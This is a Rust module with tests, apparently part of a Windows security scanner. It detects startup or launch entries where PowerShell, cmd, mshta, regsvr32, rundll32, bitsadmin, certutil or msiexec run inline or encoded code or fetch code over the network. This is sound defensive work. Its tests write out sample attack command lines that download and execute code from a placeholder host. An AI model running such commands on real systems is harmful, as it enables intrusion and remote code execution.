//! Interpreters and system programs told to run code written into the command line itself, or
//! fetched from another computer.

use crate::leftovers::Launch;
use crate::leftovers::command::{file_name, next_arg};

/// Programs that run code they are handed. Their own signature says nothing about what runs.
pub(super) const HOSTS: [&str; 17] = [
    "cmd",
    "powershell",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "msiexec",
    "bitsadmin",
    "certutil",
    "msbuild",
    "installutil",
    "regasm",
    "regsvcs",
    "conhost",
    "forfiles",
];

const POWERSHELL: &[&str] = &["powershell", "pwsh"];

/// A pattern an entry's command matched.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct Match {
    /// The program's name, such as `powershell`.
    pub program: String,
    /// What it is told to run, such as "an encoded PowerShell command".
    pub what: &'static str,
    /// The argument that matched, or the inline command.
    pub argument: String,
}

struct Pattern {
    programs: &'static [&'static str],
    test: Test,
    what: &'static str,
}

enum Test {
    /// A switch written with `-`, `/` or a dash PowerShell accepts, named one of `names` or a
    /// prefix of `long` at least `min` characters long.
    Switch {
        names: &'static [&'static str],
        long: &'static str,
        min: usize,
    },
    /// An argument starting with one of these, ignoring case.
    Prefix(&'static [&'static str]),
    /// An argument containing one of these, ignoring case.
    Contains(&'static [&'static str]),
    /// A PowerShell command given as a plain argument, without `-File`.
    PowerShellPositional,
    /// Commands chained or piped in one `cmd /c` line.
    CmdChain,
}

const PATTERNS: &[Pattern] = &[
    Pattern {
        programs: POWERSHELL,
        test: Test::Switch {
            names: &["e", "ec"],
            long: "encodedcommand",
            min: 2,
        },
        what: "an encoded PowerShell command",
    },
    Pattern {
        programs: POWERSHELL,
        test: Test::Switch {
            names: &["c", "cwa", "commandwithargs"],
            long: "command",
            min: 3,
        },
        what: "a PowerShell command written into the entry",
    },
    Pattern {
        programs: POWERSHELL,
        test: Test::PowerShellPositional,
        what: "a PowerShell command written into the entry",
    },
    Pattern {
        programs: &["cmd", "%comspec%"],
        test: Test::CmdChain,
        what: "several commands chained in one cmd line",
    },
    Pattern {
        programs: &["mshta"],
        test: Test::Prefix(&[
            "http:",
            "https:",
            "javascript:",
            "vbscript:",
            "about:",
            r"\\",
        ]),
        what: "a script or page named in the command",
    },
    Pattern {
        programs: &["regsvr32"],
        test: Test::Prefix(&["/i:http", "-i:http", r"/i:\\", r"-i:\\"]),
        what: "a scriptlet from another computer",
    },
    Pattern {
        programs: &["regsvr32"],
        test: Test::Contains(&["scrobj.dll"]),
        what: "the script component runtime (scrobj.dll)",
    },
    Pattern {
        programs: &["rundll32"],
        test: Test::Contains(&["javascript:", "vbscript:", "runhtmlapplication"]),
        what: "a script written into the command",
    },
    Pattern {
        programs: &["bitsadmin"],
        test: Test::Switch {
            names: &["transfer", "addfile", "download", "setnotifycmdline"],
            long: "",
            min: usize::MAX,
        },
        what: "a BITS download, or a command BITS runs when a download ends",
    },
    Pattern {
        programs: &["certutil"],
        test: Test::Switch {
            names: &["urlcache", "verifyctl", "decode", "decodehex"],
            long: "",
            min: usize::MAX,
        },
        what: "certutil downloading or decoding a file",
    },
    Pattern {
        programs: &[
            "cmd",
            "powershell",
            "pwsh",
            "wscript",
            "cscript",
            "rundll32",
            "regsvr32",
            "msiexec",
            "mshta",
        ],
        test: Test::Contains(&["http://", "https://"]),
        what: "a web address",
    },
];

/// PowerShell switches that take a value, as (name, shortest prefix PowerShell accepts).
const POWERSHELL_VALUED: [(&str, usize); 10] = [
    ("executionpolicy", 2),
    ("ep", 2),
    ("windowstyle", 1),
    ("version", 1),
    ("psconsolefile", 3),
    ("inputformat", 2),
    ("outputformat", 1),
    ("configurationname", 4),
    ("workingdirectory", 2),
    ("settingsfile", 3),
];

/// The first pattern `launch` matches; through `cmd /c`, the command it runs.
pub(super) fn find(launch: &Launch) -> Option<Match> {
    let (program, args) = match launch {
        Launch::CommandLine(line) => split(line),
        Launch::Program { path, args } => (path.trim().trim_matches('"').to_string(), args.clone()),
    };
    let name = file_name(&program).to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name).to_string();
    let args = arguments(&args);
    for pattern in PATTERNS
        .iter()
        .filter(|p| p.programs.contains(&name.as_str()))
    {
        if let Some(argument) = test(&pattern.test, &args) {
            return Some(Match {
                program: name,
                what: pattern.what,
                argument,
            });
        }
    }
    if ["cmd", "%comspec%"].contains(&name.as_str()) {
        return cmd_inner(&args)
            .and_then(|inner| find(&Launch::CommandLine(inner.replace('^', ""))));
    }
    None
}

/// The program and arguments of a command line. An unquoted path ends at `.exe`, so one with
/// spaces is read whole; a bare name ends at the first space.
fn split(line: &str) -> (String, String) {
    let line = line.trim();
    if let Some(quoted) = line.strip_prefix('"') {
        let (program, args) = quoted.split_once('"').unwrap_or((quoted, ""));
        return (program.into(), args.into());
    }
    let first = line.find(char::is_whitespace).unwrap_or(line.len());
    if !line[..first].contains('\\') {
        return (line[..first].into(), line[first..].into());
    }
    let lower = line.to_ascii_lowercase();
    let end = (lower.match_indices(".exe"))
        .map(|(i, _)| i + 4)
        .find(|&end| line[end..].is_empty() || line[end..].starts_with(char::is_whitespace))
        .unwrap_or(first);
    (line[..end].into(), line[end..].into())
}

fn arguments(args: &str) -> Vec<String> {
    let mut rest = args;
    let mut out = Vec::new();
    while let Some((arg, after)) = next_arg(rest) {
        out.push(arg);
        rest = after;
    }
    out
}

/// The name of a switch, lowercase, without its `-`, `/` or dash; `None` for an argument.
fn switch(arg: &str) -> Option<String> {
    let name = arg.trim_start_matches(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}']);
    (name.len() < arg.len() && !name.is_empty()).then(|| {
        let name = name.split_once(':').map_or(name, |(name, _)| name);
        name.to_lowercase()
    })
}

fn named(name: &str, names: &[&str], long: &str, min: usize) -> bool {
    names.contains(&name) || (name.len() >= min && long.starts_with(name))
}

fn test(test: &Test, args: &[String]) -> Option<String> {
    let lower = |arg: &String| arg.to_lowercase();
    match test {
        Test::Switch { names, long, min } => args
            .iter()
            .enumerate()
            .find(|(_, arg)| switch(arg).is_some_and(|name| named(&name, names, long, *min)))
            .map(|(i, _)| args[i..].join(" ")),
        Test::Prefix(prefixes) => args
            .iter()
            .find(|arg| prefixes.iter().any(|p| lower(arg).starts_with(p)))
            .cloned(),
        Test::Contains(needles) => args
            .iter()
            .find(|arg| needles.iter().any(|n| lower(arg).contains(n)))
            .cloned(),
        Test::PowerShellPositional => powershell_positional(args),
        Test::CmdChain => cmd_inner(args).filter(|inner| inner.contains(['&', '|'])),
    }
}

fn powershell_positional(args: &[String]) -> Option<String> {
    let mut i = 0;
    while i < args.len() {
        match switch(&args[i]) {
            Some(name) if named(&name, &["f"], "file", 1) => return None,
            Some(name)
                if POWERSHELL_VALUED
                    .iter()
                    .any(|(long, min)| named(&name, &[], long, *min)) =>
            {
                i += 2
            }
            Some(_) => i += 1,
            None => return Some(args[i..].join(" ")),
        }
    }
    None
}

/// What `cmd /c`, `/k` or `/r` is told to run.
fn cmd_inner(args: &[String]) -> Option<String> {
    let at = args
        .iter()
        .position(|arg| ["/c", "/k", "/r"].contains(&arg.to_ascii_lowercase().as_str()))?;
    let inner = args[at + 1..].join(" ");
    (!inner.trim().is_empty()).then_some(inner)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn line(text: &str) -> Option<&'static str> {
        find(&Launch::CommandLine(text.into())).map(|m| m.what)
    }

    fn program(path: &str, args: &str) -> Option<&'static str> {
        find(&Launch::Program {
            path: path.into(),
            args: args.into(),
        })
        .map(|m| m.what)
    }

    const ENCODED: Option<&str> = Some("an encoded PowerShell command");
    const INLINE: Option<&str> = Some("a PowerShell command written into the entry");

    #[test]
    fn powershell_encoded_and_inline_commands() {
        for text in [
            "powershell -enc SQBFAFgA",
            "PowerShell.exe -NoP -W Hidden -E SQBFAFgA",
            r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" /EncodedCommand SQBFAFgA"#,
            "pwsh -ec SQBFAFgA",
            "powershell \u{2013}encodedc SQBFAFgA",
        ] {
            assert_eq!(line(text), ENCODED, "{text}");
        }
        for text in [
            "powershell -Command Get-Process",
            "powershell.exe -c \"iex (gc x)\"",
            "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden \"& { start x }\"",
            r"C:\Program Files\PowerShell\7\pwsh.exe -NoLogo -com Start-Thing",
        ] {
            assert_eq!(line(text), INLINE, "{text}");
        }
        assert_eq!(
            program(
                r"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe",
                "-exec bypass -command x"
            ),
            INLINE
        );
    }

    #[test]
    fn powershell_running_a_script_file_is_not_inline() {
        for text in [
            r#"powershell -NoProfile -ExecutionPolicy Bypass -File "C:\s\run.ps1" -x"#,
            r"powershell -ep bypass -f C:\s\run.ps1",
            "powershell -NoLogo -NonInteractive",
            "powershell",
        ] {
            assert_eq!(line(text), None, "{text}");
        }
    }

    #[test]
    fn cmd_chains_and_what_cmd_runs() {
        assert_eq!(
            line(r"cmd.exe /c copy a b & start b"),
            Some("several commands chained in one cmd line")
        );
        assert_eq!(
            line(r#"C:\Windows\system32\cmd.exe /d /c "type x | more""#),
            Some("several commands chained in one cmd line")
        );
        assert_eq!(line(r"%ComSpec% /c p^ower^shell -e SQBFAFgA"), ENCODED);
        assert_eq!(line(r"cmd /c powershell -command x"), INLINE);
        assert_eq!(
            line(r"cmd /d /c %systemroot%\system32\hpatchmonTask.cmd"),
            None
        );
        assert_eq!(
            line(r#"cmd /c start "" "C:\Program Files\App\app.exe""#),
            None
        );
    }

    #[test]
    fn script_hosts_and_system_programs_fetching_code() {
        for text in [
            "mshta http://example.test/a.hta",
            "mshta.exe vbscript:Execute(\"x\")",
            r#"mshta "javascript:a=1;close()""#,
            "regsvr32 /s /n /u /i:https://example.test/a.sct scrobj.dll",
            r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";x"#,
            "bitsadmin /transfer job http://example.test/a.exe C:\\a.exe",
            "certutil -urlcache -split -f http://example.test/a a.exe",
            "CERTUTIL.EXE /decode a.b64 a.exe",
            "msiexec /i https://example.test/a.msi /qn",
            r#"wscript "\\example.test\share\a.vbs" http://example.test"#,
        ] {
            assert!(line(text).is_some(), "{text}");
        }
    }

    #[test]
    fn ordinary_commands_match_nothing() {
        for text in [
            r"%windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations",
            r"C:\Windows\System32\Rundll32.exe C:\Windows\System32\mscories.dll,Install",
            r#""C:\Program Files\Contoso Monitor\Contoso Monitor.exe" --startup"#,
            "regsvr32 /s C:\\App\\x.dll",
            "msiexec /x {1234}",
            r#"wscript //B "C:\s\launch.vbs""#,
            r"C:\Tools\certutil-gui.exe -decode",
            "reg add HKCU\\Software\\x /f /v y /d https://example.test",
        ] {
            assert_eq!(line(text), None, "{text}");
        }
    }

    #[test]
    fn the_matched_argument_is_reported() {
        let found = find(&Launch::CommandLine("powershell -nop -enc SQBFAFgA".into())).unwrap();
        assert_eq!(found.program, "powershell");
        assert_eq!(found.argument, "-enc SQBFAFgA");
    }
}
